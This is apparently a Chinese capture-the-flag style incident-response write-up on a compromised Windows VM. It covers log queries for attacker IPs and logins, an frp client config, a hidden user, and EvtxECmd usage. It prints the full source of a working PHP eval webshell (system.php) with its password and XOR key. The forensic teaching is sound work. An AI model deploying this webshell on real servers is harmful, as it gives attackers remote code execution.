# 题目
```
前景需要：小李在某单位驻场值守，深夜12点，甲方已经回家了，小李刚偷偷摸鱼后，发现安全设备有告警，于是立刻停掉了机器开始排查。

这是他的服务器系统，请你找出以下内容，并作为通关条件：

1.攻击者的IP地址（两个）？

2.攻击者的webshell文件名？

3.攻击者的webshell密码？

4.攻击者的伪QQ号？

5.攻击者的伪服务器IP地址？

6.攻击者的服务器端口？

7.攻击者是如何入侵的（选择题）？

8.攻击者的隐藏用户名？

关于靶机启动
使用Vmware启动即可，如启动错误，请升级至Vmware17.5以上

相关账户密码
用户:administrator

密码:Zgsf@qq.com
```



# 1、攻击者的两个IP地址
## (1)第一个IP :192.168.126.135
## 文件 :`C:\phpstudy_pro\Extensions\Apache2.4.39\logs\access.log.1709164800`
![alt text](../../img-2/image-15.png)
## 筛选语句 :`awk '{print $1}' access.log.1709164800 | sort | uniq -c`
![alt text](../../img-2/image-14.png)
![alt text](../../img-2/image-16.png)
## (2)第二个ip :192.168.126.129
```
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624} | Where-Object {$_.Properties[8].Value -eq 3} | ForEach-Object{
    [PSCustomObject]@{
        Time=$_.TimeCreated
        User=$_.Properties[5].Value
        IP=$_.Properties[18].Value
    }
}
```
![alt text](../../img-2/image-13.png)
### `Get-WinEvent` :读取Windows事件日志的命令
### `LogName='Security'` :读取安全日志
### `id=4624` :只拿事件ID为4624(4624:账号成功登录;4625:账号登录失败)
### `|` :管道传给过滤,将上一条命令的输出传给下一条
### `$_` :单条日志
### `Properties[8]` :对应这条日志里登录类型(LogonType)字段
### `LogonType=3`网络登录(远程RDP、SMB共享、访问页面、IPC、文件共享这类远程登录)
### `ForEach-Object{}` :循环遍历每一条筛选出来的日志记录,自定义输出格式
### `[PSCustomObject]` :构造结构化表格对象,输出整齐的表格时结果,方便阅读,导出CSV
### `Time=$_.TimeCreated` :登录发生时间
### `User=$_.Properties[5].Value` :登录的目标账号TargetUserName
### `IP=$_.Properties[18].Value` :来源IP地址

## 也可以用下面这个
```
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624} | ForEach-Object {
    $xml = [xml]$_.ToXml()
    $ns = New-Object System.Xml.XmlNamespaceManager($xml.NameTable)
    $ns.AddNamespace("ns", "http://schemas.microsoft.com/win/2004/08/events/event")
    $loginType = $xml.SelectSingleNode("//ns:Data[@Name='LogonType']", $ns).InnerText
    $accName = $xml.SelectSingleNode("//ns:Data[@Name='TargetUserName']", $ns).InnerText
    $ip = $xml.SelectSingleNode("//ns:Data[@Name='IpAddress']", $ns).InnerText
    [PSCustomObject]@{
        Time = $_.TimeCreated
        User = $accName
        LogonType = $loginType
        SourceIP = $ip
    }
} | where-Object {$_.LogonType -eq 3} | sort-Object Time

```
![alt text](../../img-2/image-12.png)
![alt text](../../img-2/image-21.png)




# 2、Webshell文件
## 从上面的access.log里可以知道上传了一个`system.php`文件
## `C:\phpstudy_pro\WWW\system.php`
```
<?php
@session_start();
@set_time_limit(0);
@error_reporting(0);
function encode($D,$K){
    for($i=0;$i<strlen($D);$i++) {
        $c = $K[$i+1&15];
        $D[$i] = $D[$i]^$c;
    }
    return $D;
}
$pass='hack6618';
$payloadName='payload';
$key='7813d1590d28a7dd';
if (isset($_POST[$pass])){
    $data=encode(base64_decode($_POST[$pass]),$key);
    if (isset($_SESSION[$payloadName])){
        $payload=encode($_SESSION[$payloadName],$key);
        if (strpos($payload,"getBasicsInfo")===false){
            $payload=encode($payload,$key);
        }
		eval($payload);
        echo substr(md5($pass.$key),0,16);
        echo base64_encode(encode(@run($data),$key));
        echo substr(md5($pass.$key),16);
    }else{
        if (strpos($data,"getBasicsInfo")!==false){
            $_SESSION[$payloadName]=encode($data,$key);
        }
    }
}

```



# 3、webshell密码 
## 从上面的system.php文件里可以知道为hack6618



# 4、攻击者的伪qq号
## 在文档里的Tencent文件夹里
## `C:\Users\Administrator\Documents\Tencent Files\777888999321`
![alt text](../../img-2/image-17.png)



# 5、攻击者的服务器端口
## 从frpc.ini这个文件可以知道为65536
## `C:\Users\Administrator\Documents\Tencent Files\777888999321\FileRecv\frp_0.54.0_windows_amd64\frp_0.54.0_windows_amd64\frpc.ini`
![alt text](../../img-2/image-18.png)


# 6、攻击者的伪服务器ip地址
## 从frpc.ini这个文件可以知道为256.256.66.88
## `C:\Users\Administrator\Documents\Tencent Files\777888999321\FileRecv\frp_0.54.0_windows_amd64\frp_0.54.0_windows_amd64\frpc.ini`
![alt text](../../img-2/image-18.png)



# 7、攻击者是如何入侵的
## 从文件夹中找到的frp可以确认是frp攻击



# 8、攻击者的隐藏用户名
## (1)`Get-LocalUser`
![alt text](../../img-2/image-19.png)
## `vmic useraccount get name,fullname,disabled`
![alt text](../../img-2/image-20.png)
## (2)
```
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624} | Where-Object {$_.Properties[8].Value -eq 3} | ForEach-Object{
    [PSCustomObject]@{
        Time=$_.TimeCreated
        User=$_.Properties[5].Value
        IP=$_.Properties[18].Value
    }
}
```
![alt text](../../img-2/image-13.png)
### `Get-WinEvent` :读取Windows事件日志的命令
### `LogName='Security'` :读取安全日志
### `id=4624` :只拿事件ID为4624(4624:账号成功登录;4625:账号登录失败)
### `|` :管道传给过滤,将上一条命令的输出传给下一条
### `$_` :单条日志
### `Properties[8]` :对应这条日志里登录类型(LogonType)字段
### `LogonType=3`网络登录(远程RDP、SMB共享、访问页面、IPC、文件共享这类远程登录)
### `ForEach-Object{}` :循环遍历每一条筛选出来的日志记录,自定义输出格式
### `[PSCustomObject]` :构造结构化表格对象,输出整齐的表格时结果,方便阅读,导出CSV
### `Time=$_.TimeCreated` :登录发生时间
### `User=$_.Properties[5].Value` :登录的目标账号TargetUserName
### `IP=$_.Properties[18].Value` :来源IP地址
```
LogonType=2 :交互式本地登录(坐在本机前面输密码登录)
LogonType=10 :远程桌面登录
```



# 日志审计工具
## writeup里用的是`Log Parser`,因为我打不开下载的官网,这里用`EvtxECmd`平替
## (1)EvtxECmd(https://ericzimmerman.github.io/)
## 下载完成后到有EvtxECmd.exe的文件夹里打开powershell
## `.\EvtxECmd.exe --sync` :先同步更新最新Maps
## `.\EvtxECmd.exe -f "C:\Windows\System32\winevt\Logs\Security.evtx" --csv .\out --csvf security_login.csv --inc 4624,4625`
## `-f` :指定单个evtx日志文件
## `--csv .\out`:输出csv到out文件夹(会自动创建out)
## `--csvf security_login.csv` :自定义csv文件名
## `--inc 4624,4625` :只包含4624登录成功、4625登录失败(过滤无关日志,速度快很多)
## 将out文件夹里生成的csv文件用excel打开,或者直接丢给ai分析
![alt text](../../img-2/image-23.png)
![alt text](../../img-2/image-22.png)
## (2)hayabusa



# CSV(Comma-Separated Values) :逗号分隔值文件
## 纯文本文件,只有一张表,无样式;一行代表一条数据,不同字段之间用逗号隔开;通用性极强,EvtxECmd、sqlmap、各种安全工具导出报表基本都是csv



# EZ Tools(https://ericzimmerman.github.io/)
## EvtxECmd :解析、提取原始日志字段,输出干净表格,偏向取证整理



# `.evtx(Windows Event Log File)` 
## Windows的事件日志二进制文件后缀
## 常见evtx日志文件(默认系统存放路径 :`C:\Windows\System32\winevt\Logs`)
## `Security.evtx` :安全日志、权限变更、账号操作等安全审计事件
## `System.evtx` :系统日志(开机、关机、服务启停、驱动报错)
## `Application.evtx` :应用程序日志(软件报错、程序事件)



# frp(Fast Reverse Proxy) 
## 开源内网穿透/方向代理工具;go语言开发,分为frps(服务端)、frpc(客户端)



# Powershell取证日志分析常用命令
## `Get-WinEvent -LogName Security` :查看本机安全日志(管理员权限)
## `Get-WinEvent -LogName Security -MaxEvents 50` :只读取最新50条
## `Get-WinEvent -Path "导出的evtx文件所在的路径"` :读取外部导出的evtx文件
## 日志事件ID
![alt text](../../img-2/image-24.png)

## 配套取证辅助命令(和日志联动)
## `Get-Process` :查看进程4688日志核对现在存活恶意进程
## `Get-NetTCPConnection` :查看网络连接(查frp出站连接)
## `Get-ScheduledTask` :查看计划任务(持久化后门)